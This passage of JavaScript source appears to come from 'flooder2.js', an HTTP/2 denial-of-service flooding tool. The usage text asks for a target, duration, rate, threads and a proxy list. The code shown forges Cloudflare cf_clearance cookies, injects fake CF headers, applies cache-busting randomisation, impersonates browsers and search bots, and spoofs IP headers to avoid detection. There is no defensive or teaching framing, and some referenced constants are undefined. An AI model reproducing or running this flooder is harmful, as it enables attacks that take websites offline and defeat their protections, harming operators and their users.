    } catch (error) {
        console.log(`\x1b[31m[ERROR]\x1b[0m Failed to save debug headers: ${error.message}`);
    }
}

function randomIntn(min, max) {
  return Math.floor(Math.random() * (max - min + 1)) + min;
}

function randomElement(elements) {
    return elements[randomIntn(0, elements.length - 1)];
}

// Define official HTTP/2 Frame Types as per IANA registry
const HTTP2_FRAME_TYPES = {
    DATA: 0x00,
    HEADERS: 0x01,
    PRIORITY: 0x02,
    RST_STREAM: 0x03,
    SETTINGS: 0x04,
    PUSH_PROMISE: 0x05,
    PING: 0x06,
    GOAWAY: 0x07,
    WINDOW_UPDATE: 0x08,
    CONTINUATION: 0x09
};

// Define official HTTP/2 Settings as per IANA registry
const HTTP2_SETTINGS = {
    HEADER_TABLE_SIZE: 0x01,
    ENABLE_PUSH: 0x02,
    MAX_CONCURRENT_STREAMS: 0x03,
    INITIAL_WINDOW_SIZE: 0x04,
    MAX_FRAME_SIZE: 0x05,
    MAX_HEADER_LIST_SIZE: 0x06,
    ENABLE_CONNECT_PROTOCOL: 0x08
};

// Define official HTTP/2 Error Codes as per IANA registry
const HTTP2_ERROR_CODES = {
    NO_ERROR: 0x00,
    PROTOCOL_ERROR: 0x01,
    INTERNAL_ERROR: 0x02,
    FLOW_CONTROL_ERROR: 0x03,
    SETTINGS_TIMEOUT: 0x04,
    STREAM_CLOSED: 0x05,
    FRAME_SIZE_ERROR: 0x06,
    REFUSED_STREAM: 0x07,
    CANCEL: 0x08,
    COMPRESSION_ERROR: 0x09,
    CONNECT_ERROR: 0x0a,
    ENHANCE_YOUR_CALM: 0x0b,
    INADEQUATE_SECURITY: 0x0c,
    HTTP_1_1_REQUIRED: 0x0d
};

// Initial values for HTTP/2 settings as per IANA registry
const HTTP2_SETTINGS_DEFAULTS = {
    [HTTP2_SETTINGS.HEADER_TABLE_SIZE]: 4096,
    [HTTP2_SETTINGS.ENABLE_PUSH]: 1,
    [HTTP2_SETTINGS.MAX_CONCURRENT_STREAMS]: Number.MAX_SAFE_INTEGER, // (infinite)
    [HTTP2_SETTINGS.INITIAL_WINDOW_SIZE]: 65535,
    [HTTP2_SETTINGS.MAX_FRAME_SIZE]: 16384,
    [HTTP2_SETTINGS.MAX_HEADER_LIST_SIZE]: Number.MAX_SAFE_INTEGER, // (infinite)
    [HTTP2_SETTINGS.ENABLE_CONNECT_PROTOCOL]: 0,
    [HTTP2_SETTINGS.NO_RFC7540_PRIORITIES]: 0,
    [HTTP2_SETTINGS.TLS_RENEG_PERMITTED]: 0,
    [HTTP2_SETTINGS.ENABLE_METADATA]: 0
};

const HTTP3 = {
    // HTTP/3 uses QUIC transport — no frame types like HTTP/2
    FRAME_TYPES: {
        DATA: 0x00,
        HEADERS: 0x01,
        CANCEL_PUSH: 0x03,
        SETTINGS: 0x04,
        PUSH_PROMISE: 0x05,
        GOAWAY: 0x07,
        MAX_PUSH_ID: 0x0d,
        PRIORITY_UPDATE: 0x0f
    },

    SETTINGS: {
        QPACK_MAX_TABLE_CAPACITY: 0x01,
        MAX_FIELD_SECTION_SIZE: 0x06,
        QPACK_BLOCKED_STREAMS: 0x07,
        ENABLE_CONNECT_PROTOCOL: 0x08,
        H3_DATAGRAM: 0x33
    }
};

// ============================================
// Bridge Mapper (H2 <-> H3 abstraction)
// ============================================

const mapFrameSemantic = (protocol, frameType) => {
    const maps = {
        [HTTP_PROTOCOL.HTTP2]: HTTP2.FRAME_TYPES,
        [HTTP_PROTOCOL.HTTP3]: HTTP3.FRAME_TYPES
    };

    const entries = Object.entries(maps[protocol] || {});
    const found = entries.find(([_, val]) => val === frameType);
    return found ? found[0] : null;
};

// Updated transformSettings function to use the official HTTP/2 settings
const transformSettings = (settings) => {
    const settingsMap = {
        "SETTINGS_HEADER_TABLE_SIZE": HTTP2_SETTINGS.HEADER_TABLE_SIZE,
        "SETTINGS_ENABLE_PUSH": HTTP2_SETTINGS.ENABLE_PUSH,
        "SETTINGS_MAX_CONCURRENT_STREAMS": HTTP2_SETTINGS.MAX_CONCURRENT_STREAMS,
        "SETTINGS_INITIAL_WINDOW_SIZE": HTTP2_SETTINGS.INITIAL_WINDOW_SIZE,
        "SETTINGS_MAX_FRAME_SIZE": HTTP2_SETTINGS.MAX_FRAME_SIZE,
        "SETTINGS_MAX_HEADER_LIST_SIZE": HTTP2_SETTINGS.MAX_HEADER_LIST_SIZE,
        "SETTINGS_ENABLE_CONNECT_PROTOCOL": HTTP2_SETTINGS.ENABLE_CONNECT_PROTOCOL,
        "SETTINGS_NO_RFC7540_PRIORITIES": HTTP2_SETTINGS.NO_RFC7540_PRIORITIES,
        "SETTINGS_TLS_RENEG_PERMITTED": HTTP2_SETTINGS.TLS_RENEG_PERMITTED,
        "SETTINGS_ENABLE_METADATA": HTTP2_SETTINGS.ENABLE_METADATA
    };
    return settings.map(([key, value]) => [settingsMap[key] || key, value]);
};

// Update the h2Settings function to include all modern HTTP/2 settings
const h2Settings = (browser) => {
    // Base settings from HTTP2_SETTINGS_DEFAULTS
    const baseSettings = { ...HTTP2_SETTINGS_DEFAULTS };
    
    // Browser-specific optimized settings based on latest versions
    const browserSettings = {
        chrome: {
            // Chrome 136+ settings (more aggressive and optimized)
            [HTTP2_SETTINGS.HEADER_TABLE_SIZE]: 65536,
            [HTTP2_SETTINGS.ENABLE_PUSH]: 0,
            [HTTP2_SETTINGS.MAX_CONCURRENT_STREAMS]: 1000,
            [HTTP2_SETTINGS.INITIAL_WINDOW_SIZE]: 6291456,
            [HTTP2_SETTINGS.MAX_FRAME_SIZE]: 16384,
            [HTTP2_SETTINGS.MAX_HEADER_LIST_SIZE]: 262144,
            [HTTP2_SETTINGS.ENABLE_CONNECT_PROTOCOL]: 1,
            [HTTP2_SETTINGS.NO_RFC7540_PRIORITIES]: 0,
            // Extended settings
            [HTTP2_SETTINGS.TLS_RENEG_PERMITTED]: 0,
            [HTTP2_SETTINGS.ENABLE_METADATA]: 0
        },
        firefox: {
            // Firefox 118+ settings (more conservative)
            [HTTP2_SETTINGS.HEADER_TABLE_SIZE]: 65536,
            [HTTP2_SETTINGS.ENABLE_PUSH]: 0,
            [HTTP2_SETTINGS.MAX_CONCURRENT_STREAMS]: 128,
            [HTTP2_SETTINGS.INITIAL_WINDOW_SIZE]: 131072,
            [HTTP2_SETTINGS.MAX_FRAME_SIZE]: 16384,
            [HTTP2_SETTINGS.MAX_HEADER_LIST_SIZE]: 65536,
            [HTTP2_SETTINGS.ENABLE_CONNECT_PROTOCOL]: 1,
            [HTTP2_SETTINGS.NO_RFC7540_PRIORITIES]: 0,
            // Extended settings
            [HTTP2_SETTINGS.TLS_RENEG_PERMITTED]: 0,
            [HTTP2_SETTINGS.ENABLE_METADATA]: 0
        },
        mobileChrome: {
            // Chrome Android 136+
            [HTTP2_SETTINGS.HEADER_TABLE_SIZE]: 65536,
            [HTTP2_SETTINGS.ENABLE_PUSH]: 0,
            [HTTP2_SETTINGS.MAX_CONCURRENT_STREAMS]: 500,
            [HTTP2_SETTINGS.INITIAL_WINDOW_SIZE]: 1048576,
            [HTTP2_SETTINGS.MAX_FRAME_SIZE]: 16384,
            [HTTP2_SETTINGS.MAX_HEADER_LIST_SIZE]: 262144,
            [HTTP2_SETTINGS.ENABLE_CONNECT_PROTOCOL]: 1,
            [HTTP2_SETTINGS.NO_RFC7540_PRIORITIES]: 0,
            [HTTP2_SETTINGS.TLS_RENEG_PERMITTED]: 0,
            [HTTP2_SETTINGS.ENABLE_METADATA]: 0
        },
         edge: {
            // Microsoft Edge Chromium 136+
            [HTTP2_SETTINGS.HEADER_TABLE_SIZE]: 65536,
            [HTTP2_SETTINGS.ENABLE_PUSH]: 0,
            [HTTP2_SETTINGS.MAX_CONCURRENT_STREAMS]: 1000,
            [HTTP2_SETTINGS.INITIAL_WINDOW_SIZE]: 6291456,
            [HTTP2_SETTINGS.MAX_FRAME_SIZE]: 16384,
            [HTTP2_SETTINGS.MAX_HEADER_LIST_SIZE]: 262144,
            [HTTP2_SETTINGS.ENABLE_CONNECT_PROTOCOL]: 1,
            [HTTP2_SETTINGS.NO_RFC7540_PRIORITIES]: 0,
            [HTTP2_SETTINGS.TLS_RENEG_PERMITTED]: 0,
            [HTTP2_SETTINGS.ENABLE_METADATA]: 0
        }
    };

    // Convert the settings object to the format expected by the transformSettings function
    const settings = [];
    const selectedSettings = browserSettings[browser] || browserSettings.chrome;
    
    for (const [key, value] of Object.entries(selectedSettings)) {
        const settingName = Object.entries(HTTP2_SETTINGS).find(([name, code]) => code == key)?.[0];
        if (settingName) {
            settings.push([`SETTINGS_${settingName}`, value]);
        }
    }
    
    return Object.fromEntries(settings);
};

// Function to generate cf_clearance bypass cookie
function generateBypassCookie() {
    const timestampString = Math.floor(Date.now() / 1000);
    return `cf_clearance=${randstr(22)}_${randstr(1)}.${randstr(3)}.${randstr(14)}-${timestampString}-1.2.1.1-${randstr(6)}+${randstr(80)}=`;
}

// Enhanced function to bypass Cloudflare and other CDN caches
function bypassCache(hostname, path) {
    // Return object with all bypass techniques
    const result = {
        headers: {},
        path: '',
        queryString: '',
        randomizedPath: ''
    };
    
    // Only apply if cache option is enabled
    if (!options.cache) {
        return result;
    }
    
    try {
        // 1. Create dedicated cache-busting headers
        result.headers = generateCacheHeaders();
        
        // 2. Generate random query parameters
        result.queryString = generateRandomQueryString(path);
        
        // 3. Generate random path variation
        result.randomizedPath = generateRandomPath(path);
        
        // Construct full path with query parameters
        result.fullPath = result.randomizedPath + result.queryString;
        
        return result;
    } catch (error) {
        trackCacheError(error);
        return { headers: {}, path: '', queryString: '', randomizedPath: '' };
    }
}

// Generate cache-specific headers
function generateCacheHeaders() {
    const headers = {};
    
    // Standard cache control headers
    headers["cache-control"] = randomElement([
        "no-cache, no-store, must-revalidate, max-age=0",
        "max-age=0, no-cache, no-store, must-revalidate",
        "no-store, no-cache, must-revalidate, proxy-revalidate",
        "no-cache, must-revalidate, proxy-revalidate, max-age=0"
    ]);
    
    headers["pragma"] = "no-cache";
    headers["expires"] = "0";
    
    // Add cache-busting identifiers
    headers["x-cache-buster"] = randstr(10);
    
    // Limit the number of additional headers to reduce complexity
    const additionalHeaderCount = Math.floor(Math.random() * 3); // 0-2 additional headers
    
    const possibleHeaders = [
        // CDN-specific headers
        () => {
            headers["CF-Cache-Status"] = randomElement(["BYPASS", "DYNAMIC", "EXPIRED"]);
        },
        // Country code
        () => {
            headers["CF-IPCountry"] = randomElement(["US", "GB", "DE", "FR", "JP", "AU", "CA"]);
        },
        // Ray ID
        () => {
            const rayId = randstr(16).toLowerCase();
            headers["CF-RAY"] = `${rayId}-${randomElement(["FRA", "AMS", "LHR", "CDG"])}`;
        },
        // Age header
        () => {
            headers["Age"] = "0";
        }
    ];
    
    // Add a limited number of additional headers
    const selectedIndices = new Set();
    while (selectedIndices.size < additionalHeaderCount && selectedIndices.size < possibleHeaders.length) {
        const randomIndex = Math.floor(Math.random() * possibleHeaders.length);
        if (!selectedIndices.has(randomIndex)) {
            selectedIndices.add(randomIndex);
            try {
                possibleHeaders[randomIndex]();
            } catch (e) {
                // Ignore errors in header generation
            }
        }
    }
    
    return headers;
}

// Generate random query string parameters
function generateRandomQueryString(originalPath) {
    try {
        // Timestamp for cache busting
    const timestamp = Date.now();
    let queryParams = [];
    
        // Always add timestamp parameter with random name
        const timeParamNames = ["_", "t", "ts", "time", "timestamp", "cache"];
        queryParams.push(`${randomElement(timeParamNames)}=${timestamp}`);
    
        // Add 1-3 random parameters (reduced from 2-7)
        const numParams = Math.floor(Math.random() * 3) + 1;
    for (let i = 0; i < numParams; i++) {
            // Simple random parameters
            const paramName = randstr(4).toLowerCase();
            const paramValue = randstr(5);
            queryParams.push(`${paramName}=${paramValue}`);
        }
        
        const queryString = queryParams.join('&');
        return originalPath.includes('?') ? '&' + queryString : '?' + queryString;
    } catch (error) {
        console.log(`\x1b[31m[ERROR]\x1b[0m Query string generation error: ${error.message}`);
        return originalPath.includes('?') ? '&_=' + Date.now() : '?_=' + Date.now();
    }
}

// Generate random path variations
function generateRandomPath(originalPath) {
    try {
        // Keep original path in most cases to avoid breaking functionality
        if (Math.random() < 0.8) {
            return originalPath;
        }
        
        // Extract the base path before any query string
        let basePath = originalPath.split('?')[0];
        
        // Simple path modification - just add a random suffix
        return basePath + '/' + randstr(5).toLowerCase();
    } catch (error) {
        console.log(`\x1b[31m[ERROR]\x1b[0m Path modification error: ${error.message}`);
        return originalPath;
    }
}

// Function to generate realistic browser plugins based on browser type
function generateFakePlugins(browser) {
    // Common PDF plugins
    const pdfPlugins = [
        {name: "Chrome PDF Plugin", description: "Portable Document Format", filename: "internal-pdf-viewer", mimeTypes: ["application/pdf"]},
        {name: "PDF.js", description: "Portable Document Format", filename: "pdf.js", mimeTypes: ["application/pdf"]}
    ];
    
    // Flash plugins (legacy but still sometimes expected)
    const flashPlugins = [
        {name: "Shockwave Flash", description: "Shockwave Flash 32.0 r0", filename: "pepflashplayer.dll", mimeTypes: ["application/x-shockwave-flash"]}
    ];
    
    // Media plugins
    const mediaPlugins = [
        {name: "QuickTime Plug-in", description: "The QuickTime Plugin allows you to view a wide variety of multimedia", filename: "npqtplugin.dll", mimeTypes: ["video/quicktime", "image/x-macpaint", "image/x-quicktime"]},
        {name: "VLC Web Plugin", description: "VLC Web Plugin", filename: "npvlc.dll", mimeTypes: ["application/x-vlc-plugin", "video/x-msvideo"]},
        {name: "Windows Media Player Plug-in", description: "Windows Media Player Plugin", filename: "np-mswmp.dll", mimeTypes: ["application/x-ms-wmp", "video/x-ms-asf"]}
    ];
    
    // Browser-specific plugins
    const chromePlugins = [
        {name: "Native Client", description: "Native Client", filename: "internal-nacl-plugin", mimeTypes: ["application/x-nacl", "application/x-pnacl"]},
        {name: "Chrome Remote Desktop Viewer", description: "This plugin allows you to securely access other computers", filename: "internal-remoting-viewer", mimeTypes: ["application/vnd.chromium.remoting-viewer"]}
    ];
    
    const firefoxPlugins = [
        {name: "Widevine Content Decryption Module", description: "Enables Widevine licenses for playback of HTML audio/video content.", filename: "libwidevinecdm.so", mimeTypes: ["application/x-ppapi-widevine-cdm"]},
        {name: "OpenH264 Video Codec", description: "OpenH264 Video Codec provided by Cisco Systems, Inc.", filename: "openh264.dll", mimeTypes: ["video/h264"]}
    ];
    
    // Select plugins based on browser
    let plugins = [...pdfPlugins];
    
    // Add browser-specific plugins
    if (browser === 'chrome') {
        plugins = [...plugins, ...chromePlugins];
        
        // Chrome might have more random variation in plugins
        if (Math.random() < 0.7) {
            plugins.push(mediaPlugins[Math.floor(Math.random() * mediaPlugins.length)]);
        }
    } else {
        plugins = [...plugins, ...firefoxPlugins];
    }
    
    // Sometimes add Flash (low probability as it's deprecated)
    if (Math.random() < 0.2) {
        plugins.push(flashPlugins[0]);
    }
    
    // Format plugin info for headers
    const pluginsInfo = plugins.map(plugin => {
        return {
            name: plugin.name,
            description: plugin.description,
            mimeTypes: plugin.mimeTypes.join(',')
        };
    });
    
    return {
        count: plugins.length,
        list: pluginsInfo
    };
}

// Function to encode plugin data into custom headers
function addPluginHeaders(headers, browser) {
    const plugins = generateFakePlugins(browser);
    
    // Add custom headers with plugin info
    // We encode the data in base64 to avoid any parsing issues
    const pluginData = Buffer.from(JSON.stringify(plugins)).toString('base64');
    
    // Add plugin info via custom headers that look like they're from a browser extension
    headers["sec-ch-ua-plugins"] = `"Plugins: ${plugins.count}"`;
    
    // Add plugin headers with random ID to look more legitimate
    const randomId = Math.floor(Math.random() * 1000000);
    headers["x-plugins-data"] = `id=${randomId};count=${plugins.count}`;
    
    // Add media capability header that browsers with plugins would typically have
    if (Math.random() < 0.7) {
        headers["sec-ch-ua-full-version-list"] += `;v="plugins:${plugins.count}"`;
    }
    
    return headers;
}

const generateHeaders = (browser, parsedTarget) => {
    const versions = {
        chrome: { min: 136, max: 136 }, // Updated Chrome version to 136
        firefox: { min: 118, max: 118 },  // Updated Firefox version to 118
        mobileChrome: { min: 136, max: 136 },
        edge: { min: 136, max: 136 }
    };

    const browserVersion = versions[browser] || versions.chrome;
    // const version = Math.floor(Math.random() * (versions[browser].max - versions[browser].min + 1)) + versions[browser].min;
    const version = Math.floor(
    Math.random() * (browserVersion.max - browserVersion.min + 1)
) + browserVersion.min;
    
    const fullVersions = {
        chrome: `${version}.0.${Math.floor(4000 + Math.random() * 1000)}.${Math.floor(100 + Math.random() * 200)}`,
        firefox: `${version}.0`,
        mobileChrome: `${version}.0.${Math.floor(4000 + Math.random() * 1000)}.${Math.floor(100 + Math.random() * 200)}`,
        edge: `${version}.0.${Math.floor(4000 + Math.random() * 1000)}.${Math.floor(100 + Math.random() * 200)}`
    };

    const brandsList = {
        chrome: [
            { brand: "Chromium", version: fullVersions.chrome.split('.')[0] },
            { brand: "Google Chrome", version: fullVersions.chrome.split('.')[0] },
            { brand: "Not:A-Brand", version: "99" }
        ],
        firefox: [
            { brand: "Firefox", version: fullVersions.firefox },
            { brand: "Gecko", version: "20100101" }
        ],
         edge: [
            { brand: "Chromium", version: String(version) },
            { brand: "Microsoft Edge", version: String(version) },
            { brand: "Not_A Brand", version: "99" }
        ],
        mobileChrome: [
            { brand: "Chromium", version: String(version) },
            { brand: "Google Chrome", version: String(version) },
            {   brand: "Not_A Brand", version: "99" }
        ]
    };

    const secChUA = brandsList[browser]
        .map(b => `"${b.brand}";v="${b.version}"`)
        .join(", ");

    const secChUAFullVersionList = brandsList[browser]
        .map(b => `"${b.brand}";v="${b.version}.0.0.0"`)
        .join(", ");
        
    const platforms = {
        chrome: "Win64",
        firefox: "Win64",
        mobileChrome: "Android",
        edge: "Win64"
    };
    const platform = platforms[browser];

    // Use exact Firefox user-agent as requested
    const userAgents = {
        chrome: `Mozilla/5.0 (iPhone; CPU iPhone OS 17_7_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) FxiOS/138.0 Mobile/15E148 Safari/605.1.15`,
        firefox: `Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:118.0) Gecko/20100101 Firefox/118.0`,
        mobileChrome: `Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Mobile Safari/537.36`,
        edge: `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36 Edg/136.0.0.0`
    };
    
    // If fakebot option is enabled, use a bot user agent instead
    if (options.fakebot) {
        // Select a random bot user agent
        const botUserAgent = botUserAgents[Math.floor(Math.random() * botUserAgents.length)];
        
        // Override both user agents to use the bot user agent
        userAgents.chrome = botUserAgent;
        userAgents.firefox = botUserAgent;
    }

    // Create bypass cookie only if bfm option is enabled
    const bypassCookie = options.bfm ? generateBypassCookie() : '';
    
    // Create combined cookie header based on options
    let cookieHeader = '';
    
    // Add BFM cookie if enabled
    if (options.bfm && bypassCookie) {
        cookieHeader = bypassCookie;
    }
    
    // Cookie header captured from the browser (--headers JSON) wins
    if (options.headers && options.headers['cookie']) {
        cookieHeader = cookieHeader ? `${cookieHeader}; ${options.headers['cookie']}` : options.headers['cookie'];
    }
    // Prioritize manual cookie over fetched cookies
    else if (options.manualCookie) {
        cookieHeader = cookieHeader ? `${cookieHeader}; ${options.manualCookie}` : options.manualCookie;
    }
    // Add fetched or file cookies if enabled and available
    else if ((options.cookie || options.autoCookie) && targetCookies) {
        cookieHeader = cookieHeader ? `${cookieHeader}; ${targetCookies}` : targetCookies;
    }

    // Apply cache bypassing techniques with error handling
    let cacheBypass = { headers: {}, queryString: '' };
    try {
        if (options.cache) {
            cacheBypass = bypassCache(parsedTarget.host, parsedTarget.path);
        }
    } catch (error) {
        trackCacheError(error);
    }

    // Create simplified cache headers map
    const cacheHeadersMap = {
        chrome: {
            ...(options.cache ? cacheBypass.headers : {})
        },
        firefox: {
            ...(options.cache ? cacheBypass.headers : {})
        }
    };

    const headersMap = {
        chrome: {
            ":method": "GET",
            ":authority": parsedTarget.host,
            ":scheme": "https",
            ":path": parsedTarget.path, // Use original path as user modified
            // Only add query string if cache is enabled and the query string exists
            ...(options.cache && cacheBypass.queryString ? { ":path": parsedTarget.path + cacheBypass.queryString } : {}),

            "sec-ch-ua": `"Google Chrome";v="136", "Chromium";v="136", "Not.A/Brand";v="24"`,
            "sec-ch-ua-mobile": "?0", // Always mobile for iOS use ?1
            "sec-ch-ua-platform": `"Windows"`, // For Iphone use iOS
            "sec-ch-ua-platform-version": `"10.0.0"`,
            // "sec-ch-ua-model": `"iPhone"`,
            "sec-ch-ua-full-version-list": `"Google Chrome";v="136.0.0.0", "Chromium";v="136.0.0.0"`,
            "user-agent": userAgents[browser],
            
            // Add cookie header if we have any cookies
            ...(cookieHeader ? {"cookie": cookieHeader} : {}),

            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
            "accept-language": [
                "en-US,en;q=0.9", "id-ID,id;q=0.9", "fr-FR,fr;q=0.8", 
                "es-ES,es;q=0.7", "de-DE,de;q=0.9", "ja-JP,ja;q=0.8"
            ][Math.floor(Math.random() * 6)],

            "accept-encoding": [
                "gzip, deflate, br", "gzip, deflate, zstd, br", 
                "gzip, br, deflate", "br, gzip, zstd"
            ][Math.floor(Math.random() * 4)],

            // Remove the vulnerable headers
            /* Removed x-forwarded-for */
            /* Removed x-real-ip */
            /* Removed x-client-ip */
            /* Removed forwarded */

            // Add alternative headers using legitimate IPs with different names to avoid detection
            ...generateAlternativeIPHeaders(),

            "sec-fetch-dest": "document",
            "sec-fetch-mode": "navigate",
            "sec-fetch-site": ["same-origin", "same-site", "cross-site", "none"][Math.floor(Math.random() * 4)],

            ...cacheHeadersMap[browser],
                
            "upgrade-insecure-requests": Math.random() < 0.7 ? "1" : "0",
            "dnt": Math.random() < 0.5 ? "1" : "0",
            "te": "trailers",
            "priority": `"u=0, i"`,

            // Add referrer header if option is enabled
            ...(options.referrer ? {
                "referer": Math.random() < 0.5 ? 
                    "https://cloudflare.com/" : 
                    `https://${parsedTarget.host}/`
            } : {}),
        },
        firefox: {
            ":method": "GET",
            ":authority": parsedTarget.host,
            ":scheme": "https",
            ":path": parsedTarget.path, // Use original path as user modified
            // Only add query string if cache is enabled and the query string exists
            ...(options.cache && cacheBypass.queryString ? { ":path": parsedTarget.path + cacheBypass.queryString } : {}),
                
            "sec-ch-ua": secChUA,
            "sec-ch-ua-mobile": Math.random() < 0.4 ? "?1" : "?0",
            "sec-ch-ua-platform": `"${platforms[browser]}"`,
            "user-agent": userAgents[browser],
            
            // Add cookie header if we have any cookies
            ...(cookieHeader ? {"cookie": cookieHeader} : {}),

            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
            "accept-language": "en-US,en;q=0.5",
            "accept-encoding": "gzip, deflate, br",

            // Remove the vulnerable headers and use alternative ones instead
            /* Removed x-forwarded-for */
            /* Removed x-real-ip */
            
            // Add alternative headers using legitimate IPs
            ...generateAlternativeIPHeaders(),

            "sec-fetch-dest": "document",
            "sec-fetch-mode": "navigate",
            "sec-fetch-site": "cross-site",
            "sec-fetch-user": "?1",

            ...cacheHeadersMap[browser],
            
            "upgrade-insecure-requests": "1",
            "te": "trailers",

            // Add referrer header if option is enabled
            ...(options.referrer ? {
                "referer": Math.random() < 0.5 ? 
                    "https://cloudflare.com/" : 
                    `https://${parsedTarget.host}/`
            } : {}),
        }
    };

    // Add plugin headers to make the request look more authentic
    const headers = addPluginHeaders(headersMap[browser], browser);
    applyCustomHeaders(headers);

    // --no-spoof-ip: drop the synthetic proxy-IP headers (cdn-loop, via,
    // x-forwarded-proto, ...) so the request matches what the real Chrome
    // sent for the cookie (CF binds cf_clearance to the edge view + fp).
    const spoofIP = process.env.FLOODER_SPOOF_IP !== 'false';
    if (!spoofIP && options.headers) {
        const IP_HDRS = { 'cdn-loop': 1, 'true-client-ip': 1, 'via': 1, 'request-context': 1, 'x-edge-ip': 1, 'x-coming-from': 1, 'akamai-client-ip': 1, 'x-forwarded-proto': 1, 'x-forwarded-for': 1, 'x-real-ip': 1, 'x-client-ip': 1, 'forwarded': 1 };
        for (const k of Object.keys(headers)) {
            const lk = k.toLowerCase();
            if (IP_HDRS[lk] && !(lk in options.headers)) delete headers[k];
        }
    }

    return headers;
};

if (process.argv.length < 6) {
  console.log('Usage: Last Update Mrcyberteam 22 07 2026');
  console.log('node flooder2.js <target> <time> <rate> <threads> <proxy-file> [options]');
  console.log('');
  console.log('Options:');
  console.log('  --bfm <true/false>         Enable/disable BFM cookie bypass (default: false)');
  console.log('  --cookie true/false          Manually fetch cookies from the target');
  console.log('  --auto-cookie true/false   Auto-load cookies from file, runs getcookie.js if no cookie file is found = auto flood without cookies');
  console.log('  --getcookie "cookie"          Manually specify cookies');
  console.log('  --cache <true/false>       Enable/disable cache bypass (default: false)');
  console.log('  --debug <true/false>       Enable/disable debug header logging (default: false)');
  console.log('  --fakebot <true/false>     Use search engine bot User-Agents (GPTBot, Googlebot, etc)');
  console.log('  --ratelimit <number>       Max requests per proxy IP (default: unlimited)');
  console.log('  --autoratelimit <true/false>  Automatically adjust rate limits based on responses (default: false)');
  console.log('  --Referrer <true/false>    Add referrer headers alternating between cloudflare.com and target (default: false)');
  console.log('');
  console.log('Example:');
  console.log('  node flooder2.js https://example.com 60 100 4 proxies.txt --cache true --bfm true --autoratelimit true --Referrer true');
  process.exit();
}

// Daftar cipher suites lengkap & kompatibel HTTP/2
const cplist = [
  "TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:ECDHE-RSA-AES128-SHA:ECDHE-RSA-AES256-SHA:AES128-GCM-SHA256:AES256-GCM-SHA384:AES128-SHA:AES256-SHA",
  "TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:TLS_AES_128_GCM_SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-AES256-GCM-SHA384:DHE-RSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-SHA256:DHE-RSA-AES128-SHA256:ECDHE-RSA-AES256-SHA384:DHE-RSA-AES256-SHA384:ECDHE-RSA-AES256-SHA256:DHE-RSA-AES256-SHA256:HIGH:!aNULL:!eNULL:!EXPORT:!DES:!RC4:!MD5:!PSK:!SRP:!CAMELLIA",
  "TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:TLS_AES_128_GCM_SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-AES256-GCM-SHA384:DHE-RSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-SHA256:DHE-RSA-AES128-SHA256:ECDHE-RSA-AES256-SHA384:DHE-RSA-AES256-SHA384:ECDHE-RSA-AES256-SHA256:DHE-RSA-AES256-SHA256",
  "TLS_CHACHA20_POLY1305_SHA256:TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305",
  "TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-AES256-GCM-SHA384:DHE-RSA-AES128-GCM-SHA256:DHE-DSS-AES128-GCM-SHA256:kEDH+AESGCM:ECDHE-RSA-AES128-SHA256:ECDHE-ECDSA-AES128-SHA256:ECDHE-RSA-AES128-SHA:ECDHE-ECDSA-AES128-SHA:ECDHE-RSA-AES256-SHA384:ECDHE-ECDSA-AES256-SHA384:ECDHE-RSA-AES256-SHA:ECDHE-ECDSA-AES256-SHA:DHE-RSA-AES128-SHA256:DHE-RSA-AES128-SHA:DHE-DSS-AES128-SHA256:DHE-RSA-AES256-SHA256:DHE-DSS-AES256-SHA:DHE-RSA-AES256-SHA"
];
// Pilih cipher suite random
const ciphers = cplist[Math.floor(Math.random() * cplist.length)];

// Daftar TLS signature algorithms lengkap & kompatibel HTTP/2
const sigalgs = [
       'ecdsa_secp256r1_sha256',
       'ecdsa_secp384r1_sha384',
       'ecdsa_secp521r1_sha512',
       'rsa_pss_rsae_sha256',
       'rsa_pss_rsae_sha384',
       'rsa_pss_rsae_sha512',
       'rsa_pkcs1_sha256',
       'rsa_pkcs1_sha384',
       'rsa_pkcs1_sha512'
];
let SignalsList = sigalgs.join(':');

// กำหนด Elliptic Curves
const ecdhCurve = "GREASE:X25519:x25519:P-256:P-384:P-521:X448";

// กำหนด TLS options
const secureOptions = 
crypto.constants.SSL_OP_NO_SSLv2 |
crypto.constants.SSL_OP_NO_SSLv3 |
crypto.constants.SSL_OP_NO_TLSv1 |
crypto.constants.SSL_OP_NO_TLSv1_1 |
crypto.constants.ALPN_ENABLED |
crypto.constants.SSL_OP_ALLOW_UNSAFE_LEGACY_RENEGOTIATION |
crypto.constants.SSL_OP_CIPHER_SERVER_PREFERENCE |
